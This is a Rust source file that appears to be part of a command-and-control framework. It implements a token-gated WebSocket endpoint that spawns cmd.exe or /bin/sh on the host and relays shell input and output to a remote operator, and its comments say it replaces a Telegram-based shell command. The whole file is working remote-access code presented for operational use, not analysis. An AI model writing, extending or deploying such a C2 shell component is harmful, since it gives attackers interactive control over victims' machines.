//! WebSocket interactive shell — /ws/c2/shell
//!
//! Replaces Telegram's /shell command with a real PTY-like WebSocket.
//! Each WS connection spawns cmd.exe (Windows) or /bin/sh (Linux)
//! and pipes stdin/stdout/stderr between the WS and the process.

use actix_web::{web, HttpRequest, HttpResponse};
use actix_ws::Message;
use futures_util::StreamExt;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

/// WS /ws/c2/shell?tok=<c2_token> — Interactive PTY shell
pub async fn ws_shell_handler(
    req: HttpRequest,
    body: web::Payload,
) -> Result<HttpResponse, actix_web::Error> {
    // Auth via ?tok= query param (WS can't set custom headers in browser)
    if !super::auth::validate_c2_token(&req) {
        return Ok(HttpResponse::Unauthorized().body("Invalid C2 token"));
    }

    let (response, mut session, mut msg_stream) = actix_ws::handle(&req, body)?;

    // actix_web::rt::spawn works on the current actix runtime thread —
    // avoids the Send requirement that tokio::spawn imposes on MessageStream
    actix_web::rt::spawn(async move {
        let shell = if cfg!(target_os = "windows") { "cmd.exe" } else { "/bin/sh" };

        let mut child = match tokio::process::Command::new(shell)
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
        {
            Ok(c) => c,
            Err(e) => {
                let _ = session.text(format!("Failed to spawn shell: {}", e)).await;
                let _ = session.close(None).await;
                return;
            }
        };

        let mut stdin  = child.stdin.take().expect("stdin pipe");
        let mut stdout = child.stdout.take().expect("stdout pipe");
        let mut stderr = child.stderr.take().expect("stderr pipe");

        // Forward stdout → WS
        let mut session_stdout = session.clone();
        let stdout_task = actix_web::rt::spawn(async move {
            let mut buf = [0u8; 4096];
            loop {
                match stdout.read(&mut buf).await {
                    Ok(0) => break,
                    Ok(n) => {
                        let text = String::from_utf8_lossy(&buf[..n]).to_string();
                        if session_stdout.text(text).await.is_err() { break; }
                    }
                    Err(_) => break,
                }
            }
        });

        // Forward stderr → WS
        let mut session_stderr = session.clone();
        let stderr_task = actix_web::rt::spawn(async move {
            let mut buf = [0u8; 4096];
            loop {
                match stderr.read(&mut buf).await {
                    Ok(0) => break,
                    Ok(n) => {
                        let text = String::from_utf8_lossy(&buf[..n]).to_string();
                        if session_stderr.text(text).await.is_err() { break; }
                    }
                    Err(_) => break,
                }
            }
        });

        // Read WS messages → write to stdin
        while let Some(Ok(msg)) = msg_stream.next().await {
            match msg {
                Message::Text(text) => {
                    let input = text.to_string() + "\n";
                    if stdin.write_all(input.as_bytes()).await.is_err() { break; }
                }
                Message::Binary(bin) => {
                    if stdin.write_all(&bin).await.is_err() { break; }
                }
                Message::Close(_) => break,
                _ => {}
            }
        }

        // Cleanup
        drop(stdin);
        let _ = child.kill().await;
        stdout_task.abort();
        stderr_task.abort();
        let _ = session.close(None).await;
        log::info!("[C2-SHELL] Session ended");
    });

    Ok(response)
}
